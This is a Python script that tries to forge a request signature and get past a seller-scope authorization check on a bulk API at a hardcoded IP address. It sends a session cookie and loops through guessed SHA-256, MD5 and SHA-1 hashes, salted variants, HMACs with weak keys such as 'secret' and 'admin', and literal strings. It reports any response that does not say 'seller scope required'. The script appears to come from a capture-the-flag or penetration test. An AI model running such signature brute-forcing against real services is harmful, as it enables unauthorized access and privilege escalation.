import hashlib, hmac, base64, json, urllib.request, urllib.error
B="http://20.207.193.56:8800"
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36"
lsid=open('fuzz/lsid.txt').read().strip()
m="{}"
def post(payload):
    r=urllib.request.Request(B+"/api/seller/bulk", data=json.dumps(payload).encode(), headers={"User-Agent":UA,"Content-Type":"application/json","Cookie":"lsid="+lsid}, method="POST")
    try:
        with urllib.request.urlopen(r, timeout=25) as resp: return resp.status, resp.read().decode()
    except urllib.error.HTTPError as e: return e.code, e.read().decode()
    except Exception as e: return -1, str(e)
sigs=set()
def add(x):
    if isinstance(x,bytes): x=x.decode()
    sigs.add(x)
add(hashlib.sha256(m.encode()).hexdigest()); add(hashlib.md5(m.encode()).hexdigest()); add(hashlib.sha1(m.encode()).hexdigest())
add(base64.b64encode(hashlib.sha256(m.encode()).digest()).decode())
for salt in ["lumora-manifest-v1","lumora-seller-v1","lumora-bulk-v1","lumora-store-v1","lumora-ledger-v1","lumora"]:
    for mat in [m+"|"+salt, salt+"|"+m, m+salt, salt+m, m+"|"+salt+"|", "|"+m+"|"+salt]:
        add(hashlib.sha256(mat.encode()).hexdigest())
for key in ["lumora","secret","lumora-manifest-v1","lumora-seller-v1","","admin","seller"]:
    add(hmac.new(key.encode(), m.encode(), hashlib.sha256).hexdigest())
for lit in ["", "sig", "valid", "true", "ok", "null", "none", m]:
    add(lit)
print("candidates", len(sigs))
tested=0
for s in list(sigs)[:55]:
    st,b=post({"manifest":m,"sig":s})
    if st==-1:
        st,b=post({"manifest":m,"sig":s})
    if st==-1:
        print("timeout skipped", flush=True); continue
    tested+=1
    if "seller scope required" not in b:
        print("DIFF!", repr(s), st, b[:200]); break
else:
    print("no diff in", tested, "candidates")
